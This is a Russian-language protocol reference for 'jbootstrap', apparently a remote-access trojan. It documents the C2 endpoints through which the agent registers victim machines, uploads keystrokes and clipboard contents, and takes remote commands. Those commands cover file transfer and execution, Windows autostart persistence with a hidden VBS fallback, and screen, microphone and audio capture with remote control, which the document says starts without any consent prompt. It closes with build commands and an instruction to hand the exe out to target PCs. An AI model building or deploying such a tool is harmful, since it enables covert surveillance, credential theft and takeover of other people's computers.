# Протокол API jbootstrap

Клиент (payload внутри `jbootstrap.exe`) шлёт JSON по HTTP на ваш сервер.
Вшитый приёмник поднимается так же из exe:

```text
jbootstrap.exe serve              # порт 8080, слушает 0.0.0.0
jbootstrap.exe serve --port 9090
```

Свой сервер может быть на любом языке — достаточно реализовать три POST
ниже. GET-эндпоинты нужны только для удобного просмотра (вшитый сервер
их уже умеет).

Базовый URL клиент берёт из `ApiConfig.BASE_URL` (пересоберите payload
после смены IP/домена).

---

## Общие правила

- Content-Type запросов: `application/json; charset=utf-8`
- Успешный ответ: HTTP `200` и JSON вида `{"ok":true,"clientId":"..."}`
- Ошибка валидации: HTTP `400` и `{"error":"..."}`
- `clientId` — UUID, стабилен между запусками на одном ПК
- Время — Unix epoch в **миллисекундах** (`timestamp`)

---

## 1. POST `/api/v1/register`

Вызывается **один раз при старте** клиента. Сюда приходит системная
информация (имя ПК, IP, ОС и т.д.).

### Тело запроса

```json
{
  "clientId": "a1b2c3d4-....",
  "hostname": "DESKTOP-ABC",
  "username": "konon",
  "osName": "Windows 11",
  "osArch": "amd64",
  "osVersion": "10.0",
  "localIp": "192.168.1.42",
  "javaVersion": "21.0.11",
  "userHome": "C:\\Users\\konon",
  "appData": "C:\\Users\\konon\\AppData\\Roaming",
  "processors": 16,
  "totalMemoryMb": 4096,
  "registeredAt": 1730000000000
}
```

| Поле | Тип | Смысл |
| --- | --- | --- |
| `clientId` | string | ID клиента (обязателен) |
| `hostname` | string | Имя компьютера |
| `username` | string | Пользователь ОС |
| `osName` / `osArch` / `osVersion` | string | ОС |
| `localIp` | string | Локальный IPv4 |
| `javaVersion` | string | Версия JVM |
| `userHome` | string | Домашний каталог |
| `appData` | string | `%APPDATA%` (Windows) |
| `processors` | number | Число ядер |
| `totalMemoryMb` | number | Память JVM (max) |
| `registeredAt` | number | Время регистрации, ms |

### Что делать на своём сервере

Сохранить/обновить запись клиента, пометить `online = true`.

---

## 2. POST `/api/v1/heartbeat`

Пока клиент работает — раз в `HEARTBEAT_INTERVAL_SEC` секунд (по умолчанию **2**)
приходит `online`. При выходе процесса — один раз `offline`.

### Тело запроса

```json
{
  "clientId": "a1b2c3d4-....",
  "status": "online",
  "timestamp": 1730000030000,
  "hostname": "PC",
  "username": "User",
  "osName": "Windows 11",
  "osArch": "amd64",
  "osVersion": "10.0",
  "localIp": "192.168.1.10",
  "javaVersion": "21",
  "userHome": "C:\\Users\\User",
  "appData": "C:\\Users\\User\\AppData\\Roaming",
  "processors": 8,
  "totalMemoryMb": 4096
}
```

`status`: `"online"` | `"offline"`.

Поля профиля (hostname/username/…) желательно слать на каждом `online` heartbeat и в `commands/poll` —
сервер мержит их в запись клиента (после переустановки панели профиль восстанавливается без перезапуска агента).

### Ответ

```json
{ "ok": true, "clientId": "...", "reregister": false }
```

Если `reregister: true` (профиль пустой / stub) — агент сразу вызывает `/api/v1/register` снова.

### Логика «онлайн / офлайн»

- `status=online` → клиент жив
- `status=offline` → клиент явно завершился
- Если активности не было **> ~45 секунд**, сервер сам считает клиента offline
  (heartbeat/poll/SS/FS тоже продлевают online)

---

## 3. POST `/api/v1/events`

Ввод с клавиатуры и буфер обмена.

### Тело запроса

```json
{
  "clientId": "a1b2c3d4-....",
  "type": "cmd",
  "content": "hello world",
  "timestamp": 1730000045000
}
```

| `type` | Когда |
| --- | --- |
| `keys` | Накопленный ввод (~120 символов) |
| `cmd` | Строка после Enter |
| `copy` | Скопировали текст |
| `cut` | Вырезали текст |
| `paste` | Вставили текст (Ctrl+V) |

`content` — текст (длинные фрагменты могут быть обрезаны клиентом).

### Что делать на своём сервере

Писать в лог/БД по `clientId` + `timestamp` + `type` + `content`.

---

## 4. POST `/api/v1/commands/poll`

Клиент опрашивает **раз в heartbeat** (по умолчанию каждые 30 с), получает
очередь команд с панели TotalControl.

### Тело запроса

```json
{
  "clientId": "a1b2c3d4-....",
  "timestamp": 1730000030000
}
```

### Ответ

```json
{
  "ok": true,
  "commands": [
    {
      "id": "abc123",
      "type": "remove_autostart",
      "createdAt": 1730000030000,
      "status": "pending"
    },
    {
      "id": "def456",
      "type": "deploy_copy",
      "targetPath": "C:\\Users\\konon\\Desktop",
      "addAutostart": true,
      "createdAt": 1730000031000,
      "status": "pending"
    }
  ]
}
```

| `type` | Действие на ПК клиента |
| --- | --- |
| `remove_autostart` | Удалить запись из автозагрузки Windows |
| `deploy_copy` | Скопировать exe в `targetPath` (с тем же именем файла) |

Для `deploy_copy` поле `addAutostart` (по умолчанию `true`) — добавить
копию в автозагрузку после копирования.

---

## 5. POST `/api/v1/commands/ack`

Клиент подтверждает выполнение команды.

### Тело запроса

```json
{
  "clientId": "a1b2c3d4-....",
  "commandId": "abc123",
  "ok": true,
  "message": "deployed to C:\\Users\\konon\\Desktop\\jbootstrap.exe + autostart",
  "timestamp": 1730000040000
}
```

### Ответ

```json
{"ok": true, "commandId": "abc123"}
```

Результат также приходит как событие `type=cmd` в `/api/v1/events`.

---

## 6. Файловый менеджер

Команды `fs_list` / `fs_download` / `fs_upload` (через очередь команд).

| Команда | Действие агента |
| --- | --- |
| `fs_list` | Листинг `targetPath` → `POST /api/v1/fs/listing` |
| `fs_download` | Читает файл → `POST /api/v1/fs/push` (binary) |
| `fs_upload` | Качает `GET /api/v1/fs/pull/{transferId}` → пишет на диск |
| `fs_run` | Запускает файл на ПК (`wait`: ждать код выхода до 120 с) |

Лимит файла: **нет**. Опрос команд и heartbeat каждые **2 с**.

В панели TotalControl: вкладки **Keyboard** и **File Manager**.
Для исполняемых (`.exe`, `.bat`, `.cmd`, `.ps1`, `.jar`, …) — кнопки **Run** / **Run+wait**, статусы в блоке **Run status**.

---

## 7. ScreenShare

Команды `screenshare_start` / `screenshare_stop`.

1. Панель шлёт `screenshare_start` (`screen` / `mic` / `systemAudio` / `control`).
2. Агент сразу стартует захват (без UI согласия на ПК) и шлёт:
   - `POST /api/v1/ss/consent` — статус сессии
   - `POST /api/v1/ss/frame` — JPEG (~30 FPS)
   - `POST /api/v1/ss/audio` — PCM
   - `POST /api/v1/ss/input/poll` — события мыши/клавиатуры (если `control`)
3. Панель забирает поток через TotalControl API (`…/ss/frame`, `…/ss/audio`, `…/ss/input`).
4. `screenshare_stop` с панели останавливает сессию.

Системный звук ПК работает только если в Windows доступен **Stereo Mix / loopback**.
Целевой FPS экрана: **~30**.

Диагностика: агент и сервер пишут в **Dev Logs** (`POST /api/v1/devlog`, панель → вкладка Dev Logs) — gaps heartbeat, FS/SS ошибки.

---

## Автозагрузка (клиент)

Скачанный exe — **установщик**. При `run` он закрепляет в
`%LOCALAPPDATA%\jbootstrap\jbootstrap\data\`:

- `bin\jbootstrap.exe` — стабильная копия лаунчера
- `jdks\...` — своя JRE (не системная)
- `runtime\open-roaming\*.jar` — Java payload
- `agent.json` — пути для self-heal

Автозагрузка (`HKCU\...\Run\jbootstrap`) указывает на **установленный**
exe в AppData. При каждом запуске запись восстанавливается. Если exe
удалён, но jar+javaw на месте — автозапуск через скрытый VBS → `javaw`.

---

## Необязательные GET (для дашборда)

Вшитый сервер также отдаёт:

| Метод | Путь | Ответ |
| --- | --- | --- |
| GET | `/api/v1/status` | `{"status":"ok"}` |
| GET | `/api/v1/clients` | `{"clients":[ {...}, ... ]}` |
| GET | `/api/v1/clients/{clientId}/events` | `{"clientId":"...","events":[...]}` |

Свой сервер может реализовать их по желанию.

---

## Минимальный свой сервер (псевдокод)

```text
POST /api/v1/register:
  parse JSON
  upsert client by clientId
  return 200 {"ok":true,"clientId":"..."}

POST /api/v1/heartbeat:
  parse JSON
  set client.online = (status != "offline")
  set client.lastSeen = timestamp
  return 200 {"ok":true,"clientId":"..."}

POST /api/v1/events:
  parse JSON
  append event for clientId
  return 200 {"ok":true,"clientId":"..."}
```

## Как связать клиент и сервер

1. На приёмнике подними API (`jbootstrap.exe serve` или свой бэкенд, напр. cloudflare на `:9090`).
2. Собери клиент под этот URL одним командой:

   ```powershell
   .\build-client.ps1 -Server http://IP_ИЛИ_ДОМЕН:9090
   .\build-client.ps1 -Server https://panel.example.com -Name agent -Out dist
   ```

3. Раздай получившийся exe на целевые ПК.
